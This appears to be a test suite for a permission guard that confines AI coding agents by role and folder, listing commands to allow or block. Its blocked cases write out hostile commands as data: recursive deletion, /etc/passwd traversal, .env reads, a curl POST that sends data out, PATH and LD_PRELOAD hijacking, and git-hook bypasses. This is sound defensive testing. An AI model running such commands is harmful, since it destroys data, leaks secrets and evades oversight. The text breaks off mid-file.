    // o revisor e o observador (só leitura) também não escrevem ali, e a recusa é pelo motivo certo
    ...barrar('plataforma: o revisor', WEB, ['echo x > ~/mikoshi-web/a', 'rm -rf ~/mikoshi-web/src'], { somenteLeitura: true }),

    // ler segue livre — é o que o observador e o `diff` da metodologia fazem hoje
    ...liberar('plataforma: leitura', [
      'cat ~/mikoshi-web/package.json', 'ls -la ~/mikoshi-ponte', 'grep -rn foo ~/mikoshi-web/servidor', 'git -C ~/mikoshi-web log --oneline -3', 'git -C ~/mikoshi-web status',
      'cd ~/mikoshi-web && git diff', 'cd ~/mikoshi-web && ls && cat package.json', 'diff -u ~/mikoshi-ponte/metodologia.md ~/metodologia.md',
      'head -5 ~/mikoshi-ponte/sessoes/a.jsonl | jq .', 'cp ~/mikoshi-web/package.json rascunho/p.json', 'find ~/mikoshi-web/servidor -name "*.ts"'
    ]),
    ...liberar('plataforma: leitura (observador)', ['cat ~/mikoshi-ponte/sessoes/a.jsonl', 'grep -c erro ~/mikoshi-ponte/vigia.log', 'ls ~/mikoshi-web'], { somenteLeitura: true, papel: 'observador' }),
    ['plataforma: Read', ['Read', { file_path: '/home/jean/mikoshi-web/servidor/a.ts' }], 'liberar'],
    ['plataforma: Grep', ['Grep', { pattern: 'x', path: '/home/jean/mikoshi-ponte' }], 'liberar'],
    // o que NÃO é a plataforma
    ['plataforma: cat da plataforma redirecionado para fora', bash('cat ~/mikoshi-web/x > rascunho/x'), 'copia'],
    ['plataforma: o backup não é a plataforma', bash('echo x > ~/mikoshi-web-backup-2026-10-21-c/a'), 'copia'],
    ['plataforma: um clone do projeto mikoshi-web em projetos/ se escreve', ['Write', { file_path: '/home/jean/projetos/mikoshi-web/a.ts', content: 'x' }], 'copia'],
    ['plataforma: build do clone em projetos/ libera', bash('cd ~/projetos/mikoshi-web && npm run build'), 'liberar'],
    ['plataforma: leitura da plataforma e depois cd para outro projeto', bash('cd ~/mikoshi-web && ls && cd ~/projetos/dkt && npm run build'), 'liberar'],
    ['plataforma: texto de documentação que cita a plataforma', bash('echo "veja ~/mikoshi-web" > docs/nota.md'), 'copia'],
    ['plataforma: Write de doc que cita a plataforma no conteúdo', ['Write', { file_path: '/home/jean/docs/nota.md', content: 'a tela mora em ~/mikoshi-web' }], 'copia'],
    ['plataforma: outra pasta da home', bash('touch ~/nota.txt'), 'liberar'],
    ['plataforma: cwd /home/jean/projetos/dkt, relativo mikoshi-web/ é do projeto', bash('echo x > mikoshi-web/a'), 'copia', { cwd: '/home/jean/projetos/dkt' }]
  )

  // --- 11/11 (REIN, 7.6b): o corpo de heredoc que só vai para um arquivo é dado, não comando. O `/**` do PHPDoc era lido
  // como glob na raiz e estacionava a fase como "escreve na plataforma".
  const PHP = "<?php\n\n/**\n * Entrada do caso de uso.\n */\nfinal class A {}\n"
  const API = { cwd: '/home/jean/projetos/rein/Ctrle7Api' }
  CASOS.push(
    ...liberar('heredoc: corpo só dado', [
      `cat > app/A.php <<'EOF'\n${PHP}EOF`,
      `cd /home/jean/projetos/rein/Ctrle7Api && cat > app/A.php <<'EOF'\n${PHP}EOF\ncat > app/B.php <<'EOF'\n${PHP}EOF`,
      `cat <<"FIM" > app/A.php\n${PHP}FIM`,
      `tee app/A.php <<EOF >/dev/null\n${PHP}EOF`,
      `cat > app/A.php <<-EOF\n\t/**\n\tEOF`,
      `cat > a.txt <<'EOF'\nrm -rf ~/mikoshi-web\nEOF`,
      // fase 13 da 7.6b: a string de rota do teste Pest ("/api/v1/clientes") era lida como caminho fora de /home/jean
      "cat >> tests/Feature/X.php <<'EOF'\n\nit('x', function () {\n    $r = $this->postJson('/api/v1/clientes', ['a' => 1]);\n});\nEOF"
    ], API),
    // o que vem DEPOIS do corpo continua sendo comando
    ...barrar('heredoc: depois do corpo', WEB, [`cat > a.txt <<'EOF'\n/**\nEOF\nrm -rf ~/mikoshi-web/src`], API),
    // o alvo do cat continua conferido
    ...barrar('heredoc: o alvo é a plataforma', WEB, [`cat > ~/mikoshi-web/a.ts <<'EOF'\nx\nEOF`], API),
    // quem EXECUTA o corpo segue varrido
    ...barrar('heredoc: corpo executado', WEB, [
      "bash <<'EOF'\nrm -rf ~/mikoshi-web/src\nEOF",
      "cat <<'EOF' | bash\nrm -rf ~/mikoshi-web/src\nEOF",
      'cat > a.txt <<EOF\n$(rm -rf ~/mikoshi-web/src)\nEOF'
    ], API)
  )

  // --- 2. HUSKY=0 e HUSKY_SKIP_HOOKS=1
  CASOS.push(
    ...barrar('husky: atribuição pula o hook', HOOK, [
      'HUSKY=0 git commit -m x', 'cd x && HUSKY=0 git commit -m x', 'git add . ; HUSKY=0 git commit -m x', 'ls | HUSKY=0 git commit -m x', 'git add -A || HUSKY=0 git commit -m x',
      'HUSKY_SKIP_HOOKS=1 git commit -m x', 'FOO=1 HUSKY=0 git commit -m x', 'HUSKY="0" git commit -m x', "HUSKY='0' git commit -m x", 'HUSKY=0 git -C /home/jean/projetos/x commit -m x',
      'HUSKY=0 npm test', 'export HUSKY=0', 'export HUSKY=0 && git commit -m x', 'env HUSKY=0 git commit -m x', 'exec env HUSKY=0 git commit -m x', 'nohup env HUSKY_SKIP_HOOKS=1 git commit -m x',
      'timeout 20 env HUSKY=0 git commit -m x', 'bash -c "HUSKY=0 git commit -m x"', 'sh -c "cd x && HUSKY=0 git commit -m x"', 'eval "HUSKY=0 git commit -m x"',
      'docker run -e HUSKY=0 img git commit -m x', 'docker exec --env HUSKY=0 c git commit -m x', 'docker run --env=HUSKY=0 img git commit -m x', 'echo $(HUSKY=0 git commit -m x)'
    ]),
    // texto de documentação: cita a variável sem atribuí-la
    ...liberar('husky: documentação passa', [
      'echo "HUSKY=0"', 'echo HUSKY=0 desliga o hook', 'grep -rn HUSKY=0 docs', 'grep -rn "HUSKY_SKIP_HOOKS=1" .', 'git commit -m "docs: explica o HUSKY=0"', 'HUSKY=1 git commit -m x', 'HUSKY=00 git commit -m x',
      'docker run img echo HUSKY=0', 'git log --grep=HUSKY=0'
    ]),
    ['husky: Write de doc que cita HUSKY=0 passa', ['Write', { file_path: '/home/jean/projetos/x/docs/husky.md', content: 'Para pular o hook: HUSKY=0 git commit' }], 'copia'],
    ['husky: Edit de doc que cita HUSKY_SKIP_HOOKS=1 passa', ['Edit', { file_path: '/home/jean/projetos/x/docs/husky.md', old_string: 'a', new_string: 'HUSKY_SKIP_HOOKS=1 git commit' }], 'copia'],
    ['husky: o resto do piso do hook segue valendo (--no-verify)', bash('git commit -m x --no-verify'), HOOK],
    ['husky: o resto do piso do hook segue valendo (core.hooksPath)', bash('git -c core.hooksPath=/dev/null commit -m x'), HOOK]
  )

  // --- 3. VITE_*= não é caminho (já consertado em comando.ts; as formas ao redor)
  CASOS.push(
    ...liberar('vite: base da versão libera o build', [
      'VITE_BASE=/ctrle7/6.6.0/ npm run build', 'env VITE_BASE=/ctrle7/6.6.0/ npm run build', 'export VITE_BASE=/ctrle7/6.6.0/ && npm run build',
      'VITE_BASE="/ctrle7/6.6.0/" npm run build 2>&1 | tail -5', 'cd /home/jean/projetos/rein/Ctrle7Web && VITE_BASE=/ctrle7/6.6.0/ VITE_API_URL=/ctrle7/bridge/6.6.0/api/v1 npm run build',
      'VITE_BASE=/ctrle7/6.6.0/ npx vite build --outDir dist'
    ]),
    // só o prefixo VITE_ escapa: o resto continua lido como caminho
    ...barrar('vite: só VITE_ escapa do chão', 'esta fora de', ['PATH=/etc/x npm run build', 'FOO_VITE_BASE=/etc/x npm run build', 'VITE_BASE=/ctrle7/ cat /etc/hosts', 'OUTDIR=/etc/x npm run build']),
    ['vite: o .env.local continua estacionando pelo nome', bash('cat .env.local'), 'toca segredo'],
    ['vite: VITE_BASE com .env.local no mesmo comando estaciona pelo .env.local', bash('VITE_BASE=/ctrle7/ cat .env.local'), 'toca segredo']
  )
}

// Item J da rodada 0 da REIN (28/10): o dev da fase 3 criou `~/atividades/pendencia-ctrle-no-cabecalho-da-os/provas/`, uma pasta solta
// na raiz das atividades — o chao e o home e deixava. Com `pastaDaAtividade` no ctx: outra atividade (ou pasta nova) em ~/atividades e
// recusada, e dentro da atividade so `provas/` aceita escrita. Sem o ctx, nada muda.
{
  const ATIVIDADE = { pastaDaAtividade: '/home/jean/atividades/minha', pastaDasAtividades: '/home/jean/atividades' }
  const PROVAS = 'provas vao em `/home/jean/atividades/minha/provas/`'
  CASOS.push(
    ['atividade (J): Write em outra atividade estaciona dizendo onde escrever', ['Write', { file_path: '/home/jean/atividades/outra/provas/x.txt', content: 'x' }], PROVAS, ATIVIDADE],
    ['atividade (J): mkdir de uma pasta NOVA em ~/atividades estaciona', bash('mkdir -p /home/jean/atividades/pendencia-nova/provas'), PROVAS, ATIVIDADE],
    ['atividade (J): til expande — ~/atividades/outra tambem estaciona', bash('cp saida.txt ~/atividades/outra/provas/'), 'e de outra atividade', ATIVIDADE],
    ['atividade (J): ate LER outra atividade estaciona (nada ali e desta sessao)', bash('cat /home/jean/atividades/outra/SPEC.md'), 'e de outra atividade', ATIVIDADE],
    ['atividade (J): Write em provas/ da propria atividade passa (com copia, como todo Write no chao)', ['Write', { file_path: '/home/jean/atividades/minha/provas/saida.txt', content: 'x' }], 'copia', ATIVIDADE],
    ['atividade (J): script em provas/ da propria atividade passa', bash('php /home/jean/atividades/minha/provas/prova.php'), 'liberar', ATIVIDADE],
    ['atividade (J): mkdir de provas/ da propria atividade passa', bash('mkdir -p /home/jean/atividades/minha/provas/fase-3'), 'liberar', ATIVIDADE],
    ['atividade (J): ler a propria atividade fora de provas/ passa', bash('cat /home/jean/atividades/minha/SPEC.md'), 'liberar', ATIVIDADE],
    ['atividade (J): escrever na propria atividade FORA de provas/ estaciona (o resto e da plataforma)', ['Write', { file_path: '/home/jean/atividades/minha/atividade.json', content: '{}' }], 'fora de provas/', ATIVIDADE],
    ['atividade (J): redirecionar saida para fases/ da propria atividade estaciona', bash('npm test > /home/jean/atividades/minha/fases/saida.txt'), 'fora de provas/', ATIVIDADE],
    ['atividade (J): pastaDasAtividades ausente = a pasta-mae da atividade', ['Write', { file_path: '/home/jean/atividades/outra/x.txt', content: 'x' }], PROVAS, { pastaDaAtividade: '/home/jean/atividades/minha' }],
    ['atividade (J): fora de ~/atividades a regra nao fala (o repositorio segue como sempre)', ['Write', { file_path: '/home/jean/projetos/dkt/src/x.ts', content: 'x' }], 'copia', ATIVIDADE],
    ['atividade (J): sem pastaDaAtividade no ctx nada muda (a ponte antiga)', ['Write', { file_path: '/home/jean/atividades/outra/provas/x.txt', content: 'x' }], 'copia']
  )
  // Modo teste (S, rodada 1 da REIN, 28/10): a regua e as outras rodadas da referencia ficam escondidas — ler ou escrever estaciona.
  const ESCONDIDAS = { pastasEscondidas: ['/home/jean/regua/rein-pendencia-na-os', '/home/jean/backlog/rein-2026-10-28-rodada-0', '/home/jean/atividades/rein-2026-10-28-rodada-0'], raizesExtras: ['/home/jean/atividades', '/home/jean/backlog'], somenteLeitura: true, papel: 'observador' }
  CASOS.push(
    ['escondidas (S): cat na regua da referencia estaciona dizendo que e de outra rodada', bash('cat /home/jean/regua/rein-pendencia-na-os/rodada-0/MEDICAO.md'), 'de outra rodada de teste', ESCONDIDAS],
    ['escondidas (S): ls do backlog da rodada anterior estaciona (mesmo com o backlog nas raizes extras do observador)', bash('ls /home/jean/backlog/rein-2026-10-28-rodada-0/fases'), 'de outra rodada de teste', ESCONDIDAS],
    ['escondidas (S): til expande — ~/regua/<ref> tambem estaciona', bash('cat ~/regua/rein-pendencia-na-os/REGUA.md'), 'de outra rodada de teste', ESCONDIDAS],
    ['escondidas (S): Read de atividade.json da rodada anterior estaciona', ['Read', { file_path: '/home/jean/atividades/rein-2026-10-28-rodada-0/atividade.json' }], 'de outra rodada de teste', ESCONDIDAS],
    ['escondidas (S): outra atividade do backlog, fora da lista, segue como sempre (liberar para o observador)', bash('cat /home/jean/backlog/rein-2026-10-20-outra/historico.md'), 'liberar', ESCONDIDAS],
    ['escondidas (S): sem pastasEscondidas no ctx nada muda', bash('cat /home/jean/regua/rein-pendencia-na-os/rodada-0/MEDICAO.md'), 'liberar', { raizesExtras: ['/home/jean/regua'], somenteLeitura: true, papel: 'observador' }]
  )
}

// ======================================================================================================
// 14/11 (ponto 5 da avaliação da semana, docs/AVALIACAO-PONTO-5-FERRAMENTAS.md §1): as regras E1 a E9 do envelope. Cada regra
// tem o caso da semana que deve passar e o ataque que deve continuar barrado.
// ======================================================================================================
{
  const P = '/home/jean/projetos/x'
  const DEV = { cwd: P }
  const OBS = { somenteLeitura: true, papel: 'observador', cwd: P }
  const REV = { somenteLeitura: true, cwd: P }
  const NEG_OBS = 'sessao e de OBSERVACAO'
  const ctrle = '/home/jean/projetos/rein/Ctrle'
  const escritaRestrita = [{ raiz: ctrle, nome: 'Ctrle', pastas: [`${ctrle}/api/v1`] }]
  const NA_RAIZ = { multiRepo: true, cwd: ctrle, escritaRestrita }
  const NA_API = { multiRepo: true, cwd: `${ctrle}/api/v1`, escritaRestrita }
  const SO_API = 'so se escreve em api/v1/'
  const liberar = (grupo, ctx, cmds) => cmds.map((c) => [`${grupo}: ${c.replace(/\n/g, '\\n')}`, bash(c), 'liberar', ctx])
  const barrar = (grupo, ctx, motivo, cmds) => cmds.map((c) => [`${grupo}: ${c.replace(/\n/g, '\\n')}`, bash(c), motivo, ctx])
  // E1: o tipo da recusa vai junto (e a dica, na de forma)
  const forma = (dica) => ({ tipo: 'forma', dica })
  const PISO = { tipo: 'piso' }
  const ATIV = { pastaDaAtividade: '/home/jean/atividades/minha', pastaDasAtividades: '/home/jean/atividades' }

  CASOS.push(
    // --- E1: recusa de forma (refaça com o caminho certo) × de piso (encerre relatando)
    ['E1 forma: /tmp é fora do chão, e a dica manda para a provas/ da atividade', bash('echo x > /tmp/saida.txt'), forma('/home/jean/atividades/minha/provas/'), { ...DEV, ...ATIV }],
    ['E1 forma: Write em /tmp', ['Write', { file_path: '/tmp/x.txt', content: 'x' }], forma('dentro de /home/jean')],
    ['E1 forma: ../ sem pasta conhecida', bash('cat ../../etc/hosts'), forma('caminho absoluto')],
    ['E1 forma: fora de api/v1 no Ctrl-e', bash('touch includes/novo.php'), forma('/home/jean/projetos/rein/Ctrle/api/v1/'), NA_RAIZ],
    ['E1 forma: fora de provas/ na pasta da atividade', ['Write', { file_path: '/home/jean/atividades/minha/atividade.json', content: '{}' }], forma('/home/jean/atividades/minha/provas/'), ATIV],
    ['E1 forma: outra atividade', bash('cat /home/jean/atividades/outra/SPEC.md'), forma('/home/jean/atividades/minha/provas/'), ATIV],
    ['E1 piso: segredo', bash('cat .env'), PISO],
    ['E1 piso: sistema', bash('sudo ls'), PISO],
    ['E1 piso: rede', bash('ssh outro ls'), PISO],
    ['E1 piso: push na base', bash('git push origin develop'), PISO],
    ['E1 piso: plataforma', bash('echo x > ~/mikoshi-web/a'), PISO],
    ['E1 piso: sessão só de leitura que escreve', bash('rm a.txt'), PISO, REV],
    ['E1 piso: envia dados para fora', bash('curl -X POST https://x.com/a'), PISO],

    // --- E2: X=<literal> vale para $X/${X}/"$X"; a atribuição sozinha não é escrita; nomes perigosos não são leitura
    ...liberar('E2 Ctrl-e, variável com caminho de api/v1', NA_RAIZ, ['F=api/v1/x.php; wc -l "$F"; sort -k2 "$F" | md5sum', 'F=api/v1/x.php; wc -l "${F}"', 'F=api/v1/x.php']),
    ...liberar('E2 observador, atribuição é leitura', OBS, ['F=api/v1/x.php; wc -l "$F"; sort -k2 "$F" | md5sum', 'X=foo; echo $X', 'R=$(git rev-parse --show-toplevel); git -C "$R" log -1', "N=3 M='a b'"]),
    ['E2 Ctrl-e: P com o caminho absoluto de api/v1 escreve lá dentro', bash(`P=${ctrle}/api/v1/exemplos; echo x > $P/a.php`), 'copia', NA_RAIZ],
    ...barrar('E2 o valor é julgado onde é usado', DEV, 'esta fora de /home/jean', ['F=/etc/passwd; cat "$F"', 'F=/etc; cat "${F}/passwd"', 'D=/etc; cat $D/passwd']),
    ['E2 ataque: PATH=/x:$PATH ls', bash('PATH=/x:$PATH ls'), 'esta fora de /home/jean', OBS],
    ['E2 ataque: LD_PRELOAD=/x/y.so cat a', bash('LD_PRELOAD=/x/y.so cat a'), 'esta fora de /home/jean', OBS],
    ...barrar('E2 nome perigoso não é leitura, mesmo dentro do chão', OBS, NEG_OBS, [
      'PATH=/home/jean/bin:$PATH ls', 'LD_PRELOAD=/home/jean/x/y.so cat a', 'IFS=: ; cat a', 'HOME=/home/jean/x', 'GIT_EXTERNAL_DIFF=/home/jean/x.sh git diff', 'BASH_ENV=/home/jean/x.sh', 'ENV=/home/jean/x.sh', 'PROMPT_COMMAND=ls', 'GIT_DIR=/home/jean/x/.git'
    ]),
    // atribuição que não vale com certeza no resto da linha: o $X fica opaco, como antes
    ['E2 atribuição condicional não vale depois: o $F segue opaco e o .. recusa', bash('false && F=/home/jean/a; cat $F/../../../etc/passwd'), 'sobe para fora', DEV],
    ['E2 atribuição em pipe (subshell) não vale depois', bash(`P=${ctrle}/api/v1 | cat; echo x > $P/a.php`), SO_API, NA_RAIZ],
    ['E2 atribuição condicional (depois de &&) não vale depois', bash(`false && P=${ctrle}/api/v1; echo x > $P/a.php`), SO_API, NA_RAIZ],
    ['E2 dentro de if não vale depois', bash(`if false; then\nP=${ctrle}/api/v1\nfi\necho x > $P/a.php`), SO_API, NA_RAIZ],
    ['E2 nome reaparece solto (read): dali em diante não se troca', bash(`P=${ctrle}/api/v1; read P; echo x > $P/a.php`), SO_API, NA_RAIZ],
    ['E2 dentro de aspas simples não se troca', bash(`P=${ctrle}/api/v1; echo x > '$P/a.php'`), SO_API, NA_RAIZ],

    // --- E3: texto não é caminho
    ['E3 Ctrl-e: printf com \\n para api/v1 e chmod +x (caso da semana)', bash("printf '%s\\n' a > api/v1/exemplos/x.sh && chmod +x api/v1/exemplos/x.sh"), 'liberar', NA_RAIZ],
    ...liberar('E3 heredoc de git commit -F - é dado', DEV, ["git commit -F - <<'EOF'\nfix: ajusta /api/v1/clientes e ../web\n\nCorpo com src/x.ts, C:\\temp e /etc/hosts\nEOF"]),
    ['E3 heredoc de git commit -F - em api/v1 do Ctrl-e', bash("git commit -F - <<'EOF'\nfix: ajusta includes/x.php e /etc/y\nEOF"), 'liberar', NA_API],
    ...liberar('E3 texto em -m, padrão de git grep, \\" e echo', DEV, [
      'git commit -m "/api/v1/clientes aceita POST"', 'git commit -am "volta ../x para /etc/y"', 'git tag -a v1 -m "/etc/x"', 'git grep -n "/api/v1/clientes" -- src',
      'grep -n "a \\" > /etc/x" src/a.ts', 'echo "== /etc/hosts =="', 'printf "%s\\n" /etc/passwd', 'echo C:\\temp\\x'
    ]),
    ['E3 perl -e é script, não caminho (api/v1)', bash("perl -pi -e 's#/api/v1/a#/api/v1/b#' recursos/x.php"), 'liberar', NA_API],
    ['E3 git grep no observador', bash('git grep -n "/api/v1/x" -- src'), 'liberar', OBS],
    ...barrar('E3 texto que outro comando CONSOME continua caminho', DEV, 'esta fora de /home/jean', [
      'echo /etc/passwd | xargs cat', 'cat $(echo /etc/passwd)', 'echo "$(cat /etc/passwd)"', 'while read f; do cat "$f"; done < <(echo /etc/passwd)', "printf -v F '/etc/passwd'; cat \"$F\"",
      'bash -c "echo /etc/passwd" | xargs cat', 'echo x > /etc/x', 'git commit -F /etc/msg', 'perl /etc/x.pl', "git commit -F - <<EOF\n$(cat /etc/passwd)\nEOF"
    ]),

    // --- E4: >, <, mv, rm dentro de aspas não são escrita — menos o awk/sed que grava ou executa
    ...liberar('E4 aspas são texto', OBS, [
      'grep -rn "mv " src', 'grep -rn "rm -rf" docs', 'grep -n "a > b" src/x.ts', 'grep -n "<template>" src/App.vue', "awk '$3 > 100 {print $1}' a.txt", "awk -F, '{print ($2 > 5)}' a.csv",
      "awk '{printf \"%s\\n\", $1}' a.txt"
    ]),
    ...barrar('E4 awk/sed que grava ou executa', OBS, NEG_OBS, [
      "awk 'BEGIN{system(\"touch x\")}'", "awk '{print > \"x\"}' a", "awk '{print $1 >> \"x\"}' a", "awk '{print | \"sh\"}' a", "awk 'BEGIN{\"date\" | getline d; print d}'",
      "awk 'BEGIN{while ((getline l < \"a\") > 0) print l}'", 'awk -f prog.awk a', "sed 'w x' a", "sed -n '1e id' a", "sed 's/a/b/e' a", "sed -i 's/a/b/' a", 'echo "$(touch x)"', '$(touch x)',
      'grep -rn x src > saida.txt'
    ]),

    // --- E5: git worktree list
    ...liberar('E5 git worktree list', OBS, ['git worktree list', 'git worktree list --porcelain', 'git -C /home/jean/projetos/x worktree list']),
    ...barrar('E5 o resto do worktree escreve', OBS, NEG_OBS, ['git worktree add ../y', 'git worktree remove y', 'git worktree prune']),

    // --- E6: grupos, sed sem -n, command -v
    ...liberar('E6 grupos e leituras comuns', OBS, ['( cd src && ls ) | wc -l', '{ git log -1; git status; } | head -5', "sed 's/a/b/' x.txt", "sed -E 's/(a|b)/X/g' x.txt", 'command -v php', 'command -v node npm']),
    ...barrar('E6 o grupo vale o que tem dentro', OBS, NEG_OBS, ['( cd src && touch x ) | wc -l', '{ cat a; rm b; } | head', '( cat a; touch b )', 'command php -r "x();"', "sed -i 's/a/b/' x.txt"]),

    // --- E7: teste com cauda de status ou com cd para o repositório
    ...liberar('E7 teste com a cauda de status', REV, ['npm test; echo "EXIT=$?"', 'npm test 2>&1; echo "EXIT=$?"', 'npm test; echo EXIT=$?', `cd ${P} && npm test`, 'cd sub && npm test; echo "saiu com $?"']),
    ['E7 multi-repo: cd para o repositório do projeto', bash('cd Ctrle7Api && php artisan test'), 'liberar', { somenteLeitura: true, cwd: '/home/jean/projetos/rein' }],
    ...barrar('E7 cauda ou cd que não são do teste', REV, 'sessao e de REVISAO', ['npm test; rm -rf x', 'npm test; echo $(touch x)', 'npm test | tee x; echo "EXIT=$?"', 'cd /home/jean/outro && npm test']),
    ['E7 cd sem pasta conhecida não vira teste', bash('cd x && npm test'), 'sessao e de REVISAO', { somenteLeitura: true }],
    ['E7 cd para fora do chão para no chão', bash('cd /tmp && npm test'), 'esta fora de /home/jean', REV],

    // --- E8: ../ resolvido contra a pasta e julgado pelas mesmas regras
    ...liberar('E8 ../ que cai dentro', DEV, ['cat ../y/README.md', 'ls ../', 'cd .. && cat y/a.txt', 'diff ../y/a.txt a.txt']),
    ['E8 ../ dentro de api/v1 continua em api/v1', bash('touch ../v1/recursos/x.php'), 'liberar', NA_API],
    ['E8 ler o resto do Ctrl-e por ../ continua livre', bash('cat ../../includes/x.php'), 'liberar', NA_API],
    ...barrar('E8 ../ saindo do chão', DEV, 'esta fora de /home/jean', ['cd .. && cat ../../etc/passwd', 'cat ../../../../etc/passwd', 'cat $HOME/../../etc/passwd', 'bash -c "cd a/b/c/d" && cat ../../../../../../etc/passwd', 'bash -c "cd .. && cd .. && cat ../../etc/passwd"']),
    ['E8 sem pasta conhecida, .. no meio do caminho também recusa', bash('cat src/../../../../etc/passwd'), 'sobe para fora'],
    ['E8 cd com variável deixa a pasta desconhecida', bash('cd "$X" && cat ../a'), 'sobe para fora', DEV],
    ['E8 ../ saindo de api/v1 no Ctrl-e', bash('touch ../../includes/novo.php'), SO_API, NA_API],
    ['E8 ../ até a plataforma', bash('echo x > ../../mikoshi-web/a'), 'a plataforma da Mikoshi', DEV],
    ['E8 ../ até outra atividade', bash('cat ../../outra/SPEC.md'), 'e de outra atividade', { ...ATIV, cwd: '/home/jean/atividades/minha/provas' }],

    // --- E9 (pelo envelope do observador da PO)
    ...liberar('E9 PO encadeia leituras', { somenteLeitura: true, papel: 'observador-po', cwd: '/home/jean/proj' }, [
      'cat docs/a.md | head -5', 'grep -rn x docs 2>/dev/null', 'ls docs; cat README.md', 'cat ~/backlog/s1/pendencias.json', 'grep -rn Arquivar ~/backlog/s1 --include=*.md'
    ]),
    ...barrar('E9 PO: o resto continua recusado', { somenteLeitura: true, papel: 'observador-po', cwd: '/home/jean/proj' }, 'a PO olha o produto', [
      'grep -rn x ~/backlog/s1', 'cat docs/a.md | grep x src/a.js', 'ls docs; cat src/a.js', 'cat ~/backlog/s1/atividade.json'
    ]),
    ['E9 PO: awk com system() depois do pipe', bash("cat docs/a.md | awk 'BEGIN{system(\"touch x\")}'"), NEG_OBS, { somenteLeitura: true, papel: 'observador-po', cwd: '/home/jean/proj' }],
    ['E9 PO: Grep só em .md numa pasta do backlog', ['Grep', { pattern: 'x', path: '/home/jean/backlog/s1', glob: '*.md' }], 'liberar', { somenteLeitura: true, papel: 'observador-po', cwd: '/home/jean/proj' }],
    ['E9 PO: Grep sem o filtro de .md na pasta do backlog', ['Grep', { pattern: 'x', path: '/home/jean/backlog/s1' }], 'a PO olha o produto', { somenteLeitura: true, papel: 'observador-po', cwd: '/home/jean/proj' }],

    // o que NÃO se libera (pedido do Jean): /tmp, python3 - <<EOF no Ctrle, npx na raiz do Ctrle, chmod 777
    ['nao liberar: /tmp', bash('cp a.txt /tmp/a.txt'), 'esta fora de /home/jean', DEV],
    ['nao liberar: python3 - <<EOF na raiz do Ctrl-e', bash("python3 - <<'EOF'\nopen('includes/x.php','w').write('x')\nEOF"), SO_API, NA_RAIZ],
    ['nao liberar: npx na raiz do Ctrl-e', bash('npx prettier --write .'), SO_API, NA_RAIZ],
    ['nao liberar: chmod 777', bash('chmod 777 api/v1/x.sh'), 'mexe no sistema', NA_RAIZ]
  )
}

// ======================================================================================================
// Dez/2026 — a FICHA do projeto (`.IA/environment/ambientes.json`, `preview.json`, `navegador.json`) não é escrita por agente nenhum:
// ela diz o que os agentes leem e ESCREVEM no servidor do cliente, e quem a mantém é o Jean, pela web. Ler continua livre; o
// `ambiente.md` vizinho continua editável; a fase de documentação do onboarding (`liberarFicha`) é a única que a escreve.
// ======================================================================================================
{
  const FICHA = 'ficha de ambientes do projeto'
  // os três níveis: <projeto>/.IA, <projeto>/docs/.IA e <repo>/docs/.IA (projeto com vários repositórios)
  const NIVEIS = [
    ['projeto/.IA', '/home/jean/projetos/dkt', '.IA/environment'],
    ['projeto/docs/.IA', '/home/jean/projetos/dkt', 'docs/.IA/environment'],
    ['repo/docs/.IA', '/home/jean/projetos/rein/Ctrle7Api', 'docs/.IA/environment']
  ]
  const NOMES = ['ambientes.json', 'preview.json', 'navegador.json']
  const barrar = (rotulo, entrada, ctx) => CASOS.push([rotulo, entrada, FICHA, ctx])
  for (const [nivel, pasta, amb] of NIVEIS) {
    const ctx = { cwd: pasta, pastaDaSessao: pasta }
    const abs = (n) => `${pasta}/${amb}/${n}`
    const rel = (n) => `${amb}/${n}`
    for (const n of NOMES) {
      // as ferramentas de arquivo, por caminho absoluto, relativo, com `..`, com `./` e com til
      for (const ferr of ['Write', 'Edit', 'MultiEdit']) barrar(`ficha ${nivel}: ${ferr} em ${n} (absoluto)`, [ferr, { file_path: abs(n), content: 'x', old_string: 'a', new_string: 'b' }], ctx)
      barrar(`ficha ${nivel}: Write em ${n} (relativo)`, ['Write', { file_path: rel(n), content: 'x' }], ctx)
      barrar(`ficha ${nivel}: Edit em ${n} (com ..)`, ['Edit', { file_path: `${pasta}/src/../${rel(n)}`, old_string: 'a', new_string: 'b' }], ctx)
      barrar(`ficha ${nivel}: Write em ${n} (./ e //)`, ['Write', { file_path: `./${amb}//./${n}`, content: 'x' }], ctx)
      barrar(`ficha ${nivel}: NotebookEdit em ${n}`, ['NotebookEdit', { notebook_path: abs(n), new_source: 'x' }], ctx)
      // o Bash, cada forma de escrever
      for (const cmd of [
        `echo x > ${rel(n)}`, `echo x >> ${abs(n)}`, `cat a | tee ${rel(n)}`, `cat a | tee -a ${abs(n)}`, `cp /home/jean/a ${rel(n)}`, `cp -f a ${abs(n)}`, `install -m 600 a ${abs(n)}`,
        `mv a ${rel(n)}`, `mv ${rel(n)} ${rel(n)}.velho`, `rm ${rel(n)}`, `rm -f ${abs(n)}`, `sed -i s/a/b/ ${rel(n)}`, `sed -i'' -e s/a/b/ ${abs(n)}`, `perl -pi -e s/a/b/ ${rel(n)}`,
        `truncate -s 0 ${rel(n)}`, `ln -sf a ${rel(n)}`, `ln -s ${abs(n)} atalho`, `git checkout -- ${rel(n)}`, `git checkout HEAD -- ${abs(n)}`, `git restore ${rel(n)}`, `git rm ${rel(n)}`,
        `dd if=a of=${rel(n)}`, `bash -c "echo x > ${rel(n)}"`, `cd ${amb} && echo x > ${n}`, `cd ${pasta}/${amb} && sed -i s/a/b/ ${n}`, `cd ${amb} && rm ${n}`, `cd ${amb}; mv a ${n}`,
        `cat a > ${pasta}/${rel(n)}`, `echo x > ${pasta}/src/../${rel(n)}`
      ]) barrar(`ficha ${nivel}: ${cmd}`, bash(cmd), ctx)
    }
    // a pasta `environment/` e os globs levam a ficha junto
    for (const cmd of [`rm -rf ${amb}`, `rm -r ${pasta}/${amb}`, `mv ${amb} /home/jean/projetos/velho`, `rm ${amb}/*`, `rm -f ${amb}/*.json`, `rm ${amb}/ambiente*`, `mv ${amb}/*.json /home/jean/projetos/velho`, `cp a.json ${amb}/ambientes.json`, `cp /home/jean/ambientes.json ${amb}/`])
      barrar(`ficha ${nivel}: ${cmd}`, bash(cmd), ctx)
    // criar link para a ficha, para `environment/` ou para a `.IA`: o atalho vira a porta da escrita
    for (const cmd of [`ln -s ${abs('ambientes.json')} atalho.json`, `ln -s ${amb} atalho`, `ln -s ${abs('preview.json')} /home/jean/atalho`, `ln ${rel('navegador.json')} dura.json`, `cp -s ${rel('ambientes.json')} atalho.json`, `ln -s ${amb.replace('/environment', '')} atalho-ia`])
      barrar(`ficha ${nivel}: link — ${cmd}`, bash(cmd), ctx)
    // código inline de interpretador que cita a ficha e escreve
